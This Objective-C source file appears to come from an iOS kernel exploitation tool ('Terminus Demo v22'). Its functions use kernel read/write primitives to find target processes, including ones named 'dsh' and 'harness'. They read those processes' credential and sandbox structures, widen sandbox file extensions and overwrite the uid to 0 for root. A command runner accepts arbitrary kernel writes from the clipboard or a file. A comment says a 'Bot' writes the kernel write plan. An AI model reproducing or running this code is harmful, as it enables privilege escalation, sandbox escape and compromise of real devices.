    [out appendFormat:@"[BUNDLE] list=%@ count=%lu err=%@\n", base,
        (unsigned long)dirs.count, err ? err.localizedDescription : @"-"];
    for (NSString *d in dirs) {
        NSString *p = [base stringByAppendingPathComponent:d];
        NSArray<NSString *> *items = [fm contentsOfDirectoryAtPath:p error:NULL];
        for (NSString *a in items) {
            if (![a hasSuffix:@".app"]) continue;
            NSString *ip = [[p stringByAppendingPathComponent:a]
                stringByAppendingPathComponent:@"Info.plist"];
            NSDictionary *pl = [NSDictionary dictionaryWithContentsOfFile:ip];
            if (![pl isKindOfClass:NSDictionary.class]) continue;
            NSString *bid = [pl[@"CFBundleIdentifier"] description] ?: @"";
            NSString *exe = [pl[@"CFBundleExecutable"] description] ?: @"";
            NSString *nm = [pl[@"CFBundleName"] description] ?: @"";
            NSString *bl = bid.lowercaseString;
            NSString *el = exe.lowercaseString;
            NSString *nl = nm.lowercaseString;
            if ([bl containsString:@"wsw"] || [bl containsString:@"dsh"] ||
                [el containsString:@"dsh"] || [nl containsString:@"fish"] ||
                [nl containsString:@"pocket"]) {
                [out appendFormat:@"[BUNDLE] bid=%@ exe=%@ name=%@ dir=%@\n",
                    bid, exe, nm, d];
                if (el.length && ![hints containsObject:el])
                    [hints addObject:el];
                if (nl.length && ![hints containsObject:nl])
                    [hints addObject:nl];
            }
        }
    }
}

static NSString *RCDshRun(KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# dsh-probe v22 self=%d uid=%d\n", getpid(), getuid()];
    RCProgress(@"dsh start");
    RCSbxConsumeSavedTokens(out);

    NSString *dshDir = RCDshContainerDir();
    [out appendFormat:@"[DSH] container=%@\n", dshDir ?: @"not found"];
    if (!dshDir.length) {
        [out appendString:@"FAIL: DSH container not visible (sandbox not wide)\n"];
        RCProgress(@"dsh fail container");
        return out;
    }
    NSString *tmp = [dshDir stringByAppendingPathComponent:@"tmp"];
    NSString *reportPath = [tmp stringByAppendingPathComponent:@"rc-dsh-out.txt"];
    [out appendString:RCRootPs()];

    NSMutableArray<NSString *> *hints = [NSMutableArray arrayWithObjects:
        @"dsh", @"fish", @"pocket", @"harness", nil];
    RCDshBundleHints(out, hints);
    [out appendFormat:@"[DSH] name hints=%@\n",
        [hints componentsJoinedByString:@","]];

    NSString *selfErr = nil;
    uint64_t selfProc = RCDuoProcForPIDDetailed(getpid(), info.kernelSlide,
                                                &selfErr);
    [out appendFormat:@"[DSH] self pid=%d proc=0x%llx err=%@\n", getpid(),
        selfProc, selfErr ?: @"-"];
    RCProgress(@"dsh self proc=0x%llx err=%@", selfProc, selfErr ?: @"-");

    RCDuoProcCandidate *cands = calloc(512, sizeof(*cands));
    if (!cands) {
        [out appendString:@"FAIL: out of memory\n"];
        RCWriteFile(reportPath, out);
        return out;
    }
    unsigned total = 0, buckets = 0;
    unsigned n = RCDuoProcListAll(info.kernelSlide, cands, 512, &total,
                                  &buckets);
    [out appendFormat:@"[DSH] hash total=%u buckets=%u listed=%u\n", total,
        buckets, n];
    RCProgress(@"dsh hash total=%u buckets=%u listed=%u", total, buckets, n);
    if (!n) {
        [out appendString:@"FAIL: hash table returned no procs\n"];
        free(cands);
        RCWriteFile(reportPath, out);
        return out;
    }
    unsigned detailBudget = 12, extBudget = 3, detailCount = 0;
    for (unsigned i = 0; i < n; i++) {
        char low[20];
        RCDshLowerCopy(cands[i].name, low, sizeof low);
        [out appendFormat:@"[DSH] list[%u] pid=%d proc=0x%llx name=%s\n", i,
            cands[i].pid, cands[i].proc, cands[i].name];
        if (detailCount >= detailBudget) continue;
        BOOL hit = NO;
        for (NSString *h in hints) {
            const char *hs = h.UTF8String;
            if (hs && hs[0] && strstr(low, hs)) { hit = YES; break; }
        }
        if (!hit) continue;
        detailCount++;
        uint64_t proc = cands[i].proc;
        uint32_t livePid = 0;
        RCSbxRead(proc + 0x60, &livePid, sizeof livePid);
        char comm[17] = {0};
        BOOL commOk = RCSbxRead(proc + 0x56d, comm, 16);
        uint64_t ro = RCSbxPointerStable(proc + 0x18);
        uint64_t cred = ro ? RCSbxPointerStable(ro + 0x30) : 0;
        uint64_t q0 = 0, q1 = 0;
        BOOL credOk = cred && RCSbxRead(cred + 0x18, &q0, sizeof q0) &&
            RCSbxRead(cred + 0x20, &q1, sizeof q1);
        [out appendFormat:
            @"[DSH] det[%u] listPid=%d livePid=%u comm=%s commOk=%d\n",
            detailCount, cands[i].pid, livePid, commOk ? comm : @"?",
            commOk];
        [out appendFormat:
            @"[DSH] det[%u] proc=0x%llx ro=0x%llx cred=0x%llx credOk=%d q18=0x%016llx q20=0x%016llx uid=%u ruid=%u svuid=%u\n",
            detailCount, proc, ro, cred, credOk, q0, q1,
            (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32),
            (uint32_t)(q1 & 0xffffffffULL)];
        RCProgress(@"dsh det[%u] pid=%u comm=%s cred=0x%llx uid=%u", detailCount,
                   livePid, commOk ? comm : "?", cred,
                   (uint32_t)(q0 & 0xffffffffULL));
        if (!credOk) continue;
        uint64_t label = RCSbxPointerStable(cred + 0x78);
        uint64_t sandbox = RCPlausibleHeapPointer(label) ?
            RCSbxPointerStable(label + 0x10) : 0;
        uint64_t set = RCPlausibleHeapPointer(sandbox) ?
            RCSbxPointerStable(sandbox + 0x10) : 0;
        [out appendFormat:
            @"[DSH] det[%u] label=0x%llx sandbox=0x%llx set=0x%llx\n",
            detailCount, label, sandbox, set];
        if (RCPlausibleHeapPointer(set) && extBudget) {
            extBudget--;
            RCExtRecord records[64] = {0};
            int matches = RCCollectExtensions(set, "/", NO, records, 64, out,
                                              @"DSH", NO);
            for (int k = 0; k < matches && k < 64; k++) {
                uint64_t len = 0;
                RCSbxRead(records[k].lengthAddress, &len, sizeof len);
                [out appendFormat:
                    @"[DSH] det[%u] ext[%d]=0x%llx len_addr=0x%llx len=0x%llx path=%s\n",
                    detailCount, k, records[k].extension,
                    records[k].lengthAddress, len, records[k].path];
            }
            [out appendFormat:@"[DSH] det[%u] file_extensions=%d\n",
                detailCount, matches];
        }
    }
    free(cands);
    [out appendString:@"[DSH] probe done (no kernel writes)\n"];
    RCProgress(@"dsh probe done detail=%u", detailCount);
    RCWriteFile(reportPath, out);
    return out;
}

static uint64_t RCPlanHex(NSString *text, NSString *key)
{
    for (NSString *line in [text componentsSeparatedByCharactersInSet:
            NSCharacterSet.newlineCharacterSet]) {
        NSRange eq = [line rangeOfString:@"="];
        if (eq.location == NSNotFound) continue;
        NSString *k = [[line substringToIndex:eq.location]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceCharacterSet];
        if (![k isEqualToString:key]) continue;
        NSString *v = [[line substringFromIndex:eq.location + 1]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceCharacterSet];
        return strtoull(v.UTF8String, NULL, 0);
    }
    return 0;
}

static NSString *RCPlanString(NSString *text, NSString *key)
{
    for (NSString *line in [text componentsSeparatedByCharactersInSet:
            NSCharacterSet.newlineCharacterSet]) {
        NSRange eq = [line rangeOfString:@"="];
        if (eq.location == NSNotFound) continue;
        NSString *k = [[line substringToIndex:eq.location]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceCharacterSet];
        if (![k isEqualToString:key]) continue;
        return [[line substringFromIndex:eq.location + 1]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceCharacterSet];
    }
    return nil;
}

// v22: execute the write plan the Bot wrote into <DSH tmp>/dsh-plan.txt after
// reading the probe report.  Every address is re-validated against live
// kernel state before any write.  Only two writes: one file-extension length
// (widen the sandbox) and cred+0x18 (uid/ruid -> 0).
static NSString *RCDshGoRun(KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# dshgo v22 self=%d uid=%d\n", getpid(), getuid()];
    RCProgress(@"dshgo start");
    RCSbxConsumeSavedTokens(out);
    NSString *dshDir = RCDshContainerDir();
    if (!dshDir.length) {
        [out appendString:@"FAIL: DSH container not visible\n"];
        RCProgress(@"dshgo fail container");
        return out;
    }
    NSString *tmp = [dshDir stringByAppendingPathComponent:@"tmp"];
    NSString *reportPath = [tmp
        stringByAppendingPathComponent:@"rc-dshgo-out.txt"];
    NSString *plan = [NSString stringWithContentsOfFile:
        [tmp stringByAppendingPathComponent:@"dsh-plan.txt"]
        encoding:NSUTF8StringEncoding error:NULL];
    [out appendFormat:@"[GO] plan:\n%@\n", plan ?: @"<missing>"];
    RCProgress(@"dshgo plan len=%lu", (unsigned long)plan.length);
    if (!plan.length) {
        [out appendString:@"FAIL: no dsh-plan.txt\n"];
        RCWriteFile(reportPath, out);
        return out;
    }
    uint64_t wantPid = RCPlanHex(plan, @"pid");
    uint64_t wantProc = RCPlanHex(plan, @"proc");
    uint64_t wantCred = RCPlanHex(plan, @"cred");
    uint64_t wantUid = RCPlanHex(plan, @"uid");
    uint64_t wantLabel = RCPlanHex(plan, @"label");
    uint64_t wantSet = RCPlanHex(plan, @"set");
    uint64_t wantExt = RCPlanHex(plan, @"ext");

    // v22: the plan pid is a kernel pid; look it up directly in the pid hash
    // table (allproc fallback disabled by the dispatcher).  No sysctl.
    NSString *wantName = RCPlanString(plan, @"comm");
    uint64_t proc = 0;
    if (wantPid > 0 && wantPid < 100000) {
        NSString *lookupError = nil;
        proc = RCDuoProcForPIDDetailed((pid_t)wantPid, info.kernelSlide,
                                       &lookupError);
        [out appendFormat:@"[GO] plan pid=%llu direct proc=0x%llx err=%@\n",
            (unsigned long long)wantPid, proc, lookupError ?: @"-"];
    }
    if (!wantProc || proc != wantProc) {
        [out appendFormat:
            @"FAIL: proc changed (proc=0x%llx want=%llu/0x%llx) — no writes\n",
            proc, (unsigned long long)wantPid,
            (unsigned long long)wantProc];
        RCProgress(@"dshgo fail proc");
        RCWriteFile(reportPath, out);
        return out;
    }
    uint32_t livePid = 0;
    if (!RCSbxRead(proc + 0x60, &livePid, sizeof livePid) ||
        livePid != (uint32_t)wantPid) {
        [out appendFormat:@"FAIL: live pid mismatch (live=%u want=%llu) — no writes\n",
            livePid, (unsigned long long)wantPid];
        RCProgress(@"dshgo fail live-pid");
        RCWriteFile(reportPath, out);
        return out;
    }
    char comm[17] = {0};
    if (!RCSbxRead(proc + 0x56d, comm, 16) || !comm[0]) {
        [out appendFormat:@"FAIL: comm unreadable — no writes\n"];
        RCProgress(@"dshgo fail comm-read");
        RCWriteFile(reportPath, out);
        return out;
    }
    [out appendFormat:@"[GO] comm=%s want=%s\n", comm,
        wantName.length ? wantName.UTF8String : @"<none>"];
    if (wantName.length &&
        strncmp(comm, wantName.UTF8String, wantName.length) != 0) {
        [out appendFormat:@"FAIL: comm mismatch (%s) want=%s — no writes\n",
            comm, wantName.UTF8String];
        RCProgress(@"dshgo fail comm");
        RCWriteFile(reportPath, out);
        return out;
    }
    uint64_t ro = RCSbxPointerStable(proc + 0x18);
    uint64_t cred = ro ? RCSbxPointerStable(ro + 0x30) : 0;
    uint64_t q0 = 0, q1 = 0;
    if (!wantCred || cred != wantCred || !RCSbxRead(cred + 0x18, &q0, 8) ||
        !RCSbxRead(cred + 0x20, &q1, 8)) {
        [out appendFormat:
            @"FAIL: cred changed/unreadable cred=0x%llx want=0x%llx — no writes\n",
            cred, (unsigned long long)wantCred];
        RCProgress(@"dshgo fail cred");
        RCWriteFile(reportPath, out);
        return out;
    }
    [out appendFormat:@"[GO] q18=0x%016llx q20=0x%016llx uid=%u ruid=%u\n",
        q0, q1, (uint32_t)(q0 & 0xffffffffULL), (uint32_t)(q0 >> 32)];
    if (q0 != 0 && ((q0 & 0xffffffffULL) != wantUid ||
                    (q0 >> 32) != wantUid)) {
        [out appendFormat:
            @"FAIL: uid changed (q18=0x%llx want=%llu) — no writes\n", q0,
            (unsigned long long)wantUid];
        RCProgress(@"dshgo fail uid");
        RCWriteFile(reportPath, out);
        return out;
    }
    uint64_t label = RCSbxPointerStable(cred + 0x78);
    uint64_t sandbox = RCPlausibleHeapPointer(label) ?
        RCSbxPointerStable(label + 0x10) : 0;
    uint64_t set = RCPlausibleHeapPointer(sandbox) ?
        RCSbxPointerStable(sandbox + 0x10) : 0;
    if (label != wantLabel || set != wantSet) {
        [out appendFormat:
            @"FAIL: label/set changed (label=0x%llx set=0x%llx want=0x%llx/0x%llx) — no writes\n",
            label, set, (unsigned long long)wantLabel,
            (unsigned long long)wantSet];
        RCProgress(@"dshgo fail label");
        RCWriteFile(reportPath, out);
        return out;
    }
    if (wantExt) {
        RCExtRecord records[64] = {0};
        int matches = RCCollectExtensions(set, "/", NO, records, 64, out,
                                          @"GO", NO);
        int idx = -1;
        for (int i = 0; i < matches && i < 64; i++) {
            if (records[i].extension == wantExt) {
                idx = i;
                break;
            }
        }
        if (idx < 0) {
            [out appendFormat:
                @"FAIL: ext 0x%llx not in set (matches=%d) — no writes\n",
                (unsigned long long)wantExt, matches];
            RCProgress(@"dshgo fail ext");
            RCWriteFile(reportPath, out);
            return out;
        }
        [out appendFormat:@"[GO] widen ext=0x%llx path=%s\n", wantExt,
            records[idx].path];
        RCProgress(@"dshgo widen ext=0x%llx", wantExt);
        RCClearLength(wantExt, out, @"dsh_ext");
        uint64_t lenBack = ~0ULL;
        RCSbxRead(wantExt + 0x48, &lenBack, 8);
        [out appendFormat:@"[GO] ext len readback=0x%llx\n", lenBack];
    }
    if (q0 != 0) {
        RCProgress(@"dshgo uid-begin cred=0x%llx", cred);
        RCActivateRootCred(cred, out, @"dsh");
        uint64_t back = ~0ULL;
        RCSbxRead(cred + 0x18, &back, 8);
        [out appendFormat:
            @"[GO] final cred+18=0x%016llx uid=%u ruid=%u\n", back,
            (uint32_t)(back & 0xffffffffULL), (uint32_t)(back >> 32)];
    } else {
        [out appendString:@"[GO] uid already 0, skipped\n"];
    }
    [out appendString:@"[GO] done\n"];
    RCProgress(@"dshgo done");
    RCWriteFile(reportPath, out);
    return out;
}

static NSString *RCDemoRunKernelCommands(NSString *text, KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    int mte = 0;
    size_t mteSize = sizeof mte;
    sysctlbyname("hw.optional.arm.FEAT_MTE", &mte, &mteSize, NULL, 0);
    [out appendFormat:@"# Terminus Demo v22 kernel commands\n"
        @"# base=0x%llx slide=0x%llx caps=0x%llx mte=%d\n",
        info.kernelBase, info.kernelSlide, info.capabilities, mte];
    RCProgress(@"cmd begin build=v22 mte=%d", mte);
    gRCSbxReadFailures = 0;
    gRCSbxLastReadError = nil;
    NSString *admitError = nil;
    BOOL admitted = RCBulkSessionAdmit(&admitError);
    NSString *sessionError = nil;
    BOOL sessionOpen = admitted && RCBulkSessionBegin(&sessionError);
    [out appendFormat:@"# bulk_session admitted=%d open=%d err=%@\n",
        admitted, sessionOpen,
        sessionOpen ? @"-" : (sessionError ?: admitError ?: @"?")];
    RCProgress(@"cmd bulk open=%d", sessionOpen);
    RCDuoSetDiagHook(RCDiagToProgress);
    // v22: never walk the unvalidated allproc list; hash table only.
    RCDuoSetAllprocFallbackEnabled(NO);
    for (NSString *raw in [text componentsSeparatedByString:@"\n"]) {
        NSString *line = [raw stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!line.length || [line hasPrefix:@"#"]) continue;
        NSArray<NSString *> *tok = RCDemoTokens(line);
        NSString *op = tok.firstObject.lowercaseString;
        if ([op isEqualToString:@"kread"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t size = strtoull(tok[2].UTF8String, NULL, 0);
            if (size > 0x40000) size = 0x40000;
            NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)size];
            int st = krw_kreadbuf(addr, buf.mutableBytes, (size_t)size);
            [out appendFormat:@"kread 0x%llx 0x%llx status=%d\n",
                addr, size, st];
            if (st == KRWStatusOK)
                [out appendString:RCDemoHexDump(buf.bytes, (size_t)size, addr)];
        } else if ([op isEqualToString:@"kwrite"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            NSData *d = RCDemoParseHex(tok[2]);
            if (!d.length) {
                [out appendString:@"kwrite bad-hex\n"];
                continue;
            }
            int st = krw_kwritebuf(addr, d.bytes, d.length);
            [out appendFormat:@"kwrite 0x%llx %lu status=%d\n",
                addr, (unsigned long)d.length, st];
        } else if ([op isEqualToString:@"kw64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kwrite64_exact(addr, val);
            [out appendFormat:@"kw64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"km64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kmax64(addr, val);
            [out appendFormat:@"km64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"w32"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint32_t val = (uint32_t)strtoull(tok[2].UTF8String, NULL, 0);
            uint8_t b[4] = {(uint8_t)val, (uint8_t)(val >> 8),
                            (uint8_t)(val >> 16), (uint8_t)(val >> 24)};
            int st = krw_kwritebuf(addr, b, sizeof(b));
            [out appendFormat:@"w32 0x%llx 0x%x status=%d\n", addr, val, st];
        } else if ([op isEqualToString:@"p64"] && tok.count >= 2) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t raw = 0;
            int st = krw_kreadbuf(addr, &raw, sizeof(raw));
            [out appendFormat:
                @"p64 0x%llx status=%d raw=0x%016llx canon=0x%016llx\n",
                addr, st, raw,
                RCDuoWorkerCanonicalizePointer(raw)];
        } else if ([op isEqualToString:@"self"] ||
                   ([op isEqualToString:@"proc"] && tok.count >= 2)) {
            pid_t want = [op isEqualToString:@"self"] ? getpid() :
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0);
            NSString *lookupError = nil;
            uint64_t proc = RCDuoProcForPIDDetailed(want, info.kernelSlide,
                                                    &lookupError);
            [out appendFormat:@"proc pid=%d proc=0x%016llx taskoff=0x%x err=%@\n",
                want, proc, RCDuoResolvedProcTaskOffset(), lookupError ?: @"-"];
            if (!proc) continue;
            uint8_t nb[17] = {0};
            if (krw_kreadbuf(proc + 0x56d, nb, 16) == KRWStatusOK)
                [out appendFormat:@"proc.name=%s\n", (char *)nb];
            uint64_t rawRo = 0;
            if (krw_kreadbuf(proc + 0x18, &rawRo, 8) != KRWStatusOK) {
                [out appendFormat:@"proc_ro read failed\n"];
                continue;
            }
            uint64_t ro = RCDuoWorkerCanonicalizePointer(rawRo);
            [out appendFormat:@"proc_ro raw=0x%016llx ro=0x%016llx\n",
                rawRo, ro];
            if (!ro) continue;
            uint8_t roBuf[0x80];
            if (krw_kreadbuf(ro, roBuf, sizeof(roBuf)) != KRWStatusOK) {
                [out appendFormat:@"proc_ro dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(roBuf, sizeof(roBuf), ro)];
            uint64_t rawCred = 0;
            memcpy(&rawCred, roBuf + 0x30, 8);
            uint64_t cred = RCDuoWorkerCanonicalizePointer(rawCred);
            [out appendFormat:@"ucred raw=0x%016llx cred=0x%016llx\n",
                rawCred, cred];
            if (!cred) continue;
            uint8_t cBuf[0x100];
            if (krw_kreadbuf(cred, cBuf, sizeof(cBuf)) != KRWStatusOK) {
                [out appendFormat:@"ucred dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(cBuf, sizeof(cBuf), cred)];
        } else if ([op isEqualToString:@"pdiag"] && tok.count >= 2) {
            pid_t want = (pid_t)strtoul(tok[1].UTF8String, NULL, 0);
            NSString *lookupError = nil;
            uint64_t proc = RCDuoProcForPIDDetailed(want, info.kernelSlide,
                                                    &lookupError);
            [out appendFormat:@"pdiag pid=%d proc=0x%016llx taskoff=0x%x err=%@\n",
                want, proc, RCDuoResolvedProcTaskOffset(), lookupError ?: @"-"];
            if (proc) {
                uint8_t hdr[0x100];
                if (krw_kreadbuf(proc, hdr, sizeof hdr) == KRWStatusOK)
                    [out appendString:RCDemoHexDump(hdr, sizeof hdr, proc)];
            }
        } else if ([op isEqualToString:@"sweep"]) {
            pid_t want = tok.count >= 2 ?
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0) : 0;
            unsigned seen = 0, buckets = 0;
            uint64_t proc = RCDuoProcSweepByPID(want, info.kernelSlide,
                                                &seen, &buckets);
            [out appendFormat:@"sweep wanted=%d buckets=%u procs=%u proc=0x%016llx\n",
                want, buckets, seen, proc];
        } else if ([op isEqualToString:@"sbxloc"]) {
            [out appendString:RCSbxRun(info, YES)];
        } else if ([op isEqualToString:@"sbx"]) {
            [out appendString:RCSbxRun(info, NO)];
        } else if ([op isEqualToString:@"root"]) {
            pid_t target = tok.count >= 2 ?
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0) : getpid();
            [out appendString:RCRootRun(info, target)];
        } else if ([op isEqualToString:@"ps"]) {
            [out appendString:RCRootPs()];
        } else if ([op isEqualToString:@"dshgo"]) {
            [out appendString:RCDshGoRun(info)];
        } else if ([op isEqualToString:@"dsh"]) {
            [out appendString:RCDshRun(info)];
        } else {
            [out appendFormat:@"unknown: %@\n", line];
        }
    }
    // v16: persist rc-out before ending the bulk session, so even if the
    // teardown ever panics the result (root/dsh/tokens) is already on disk.
    NSString *outPath = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-out.txt"];
    BOOL savedOut = RCWriteFile(outPath, out);
    RCProgress(@"cmd rc-out saved=%d", savedOut);
    if (sessionOpen) {
        NSString *endError = nil;
        BOOL closed = RCBulkSessionEnd(&endError);
        [out appendFormat:@"# bulk_session closed=%d err=%@\n", closed,
            closed ? @"-" : (endError ?: @"?")];
        savedOut = RCWriteFile(outPath, out);
        RCProgress(@"cmd bulk closed=%d rc-out=%d", closed, savedOut);
    }
    RCProgress(@"cmd done");
    return out;
}

static NSString *RCDemoCommandText(NSString **sourceOut)
{
    if (gRCDemoCommand.length) {
        NSString *cmd = [gRCDemoCommand stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        gRCDemoCommand = nil;
        if ([cmd hasPrefix:@"rc:"]) cmd = [cmd substringFromIndex:3];
        cmd = [cmd stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (sourceOut) *sourceOut = @"pasteboard";
        return cmd;
    }
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-cmd.txt"];
    if (![NSFileManager.defaultManager fileExistsAtPath:path]) return nil;
    NSString *text = [NSString stringWithContentsOfFile:path
        encoding:NSUTF8StringEncoding error:NULL];
    [[NSFileManager defaultManager] removeItemAtPath:path error:NULL];
    if (!text.length) return nil;
    if ([text hasPrefix:@"rc:"]) text = [text substringFromIndex:3];
    if (sourceOut) *sourceOut = @"file";
    return text;
}

// v17: the official bridge refuses to run inside the first 90 s after boot
// (daemons page in, ANE loads and stack groom are unreliable).  Wait for 120 s.
static void RCWaitBootSettled(void)
{
    for (int i = 0; i < 900; i++) {
        struct timeval boot = {0};
        size_t size = sizeof boot;
        if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0 ||
            boot.tv_sec <= 0) {
            DemoLog(@"boot wait: kern.boottime unavailable");
            return;
        }
        double age = (double)time(NULL) -
            ((double)boot.tv_sec + (double)boot.tv_usec / 1e6);
        if (age >= 120.0) {
            DemoLog([NSString stringWithFormat:
                @"boot age=%.0f s >= 120 s, starting", age]);
            RCProgress(@"boot age=%.0f ok", age);
            return;
        }
        if (i % 10 == 0) {
            DemoLog([NSString stringWithFormat:
                @"boot wait age=%.0f s (need 120)", age]);
            RCProgress(@"wait boot age=%.0f", age);
        }
        sleep(1);
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCWaitBootSettled();
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *commandSource = nil;
        NSString *command = RCDemoCommandText(&commandSource);
        if (command.length) {
            NSString *trimmed = [command stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if ([trimmed caseInsensitiveCompare:@"remotecall"] != NSOrderedSame) {
                NSString *result = RCDemoRunKernelCommands(trimmed, info);
                NSString *outPath = [NSHomeDirectory()
                    stringByAppendingPathComponent:@"Documents/rc-out.txt"];
                [result writeToFile:outPath atomically:YES
                           encoding:NSUTF8StringEncoding error:NULL];
                DemoLog([NSString stringWithFormat:
                    @"RC CMD done source=%@ out=rc-out.txt bytes=%lu",
                    commandSource, (unsigned long)result.length]);
                report(DemoPhaseDone);
                return;
            }
            DemoLog(@"RC CMD remotecall demo requested");
        } else {
            DemoLog(@"RC CMD missing: no clipboard command and no Documents/rc-cmd.txt -> skip RemoteCall (no overlay)");
            report(DemoPhaseFailed);
            return;
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
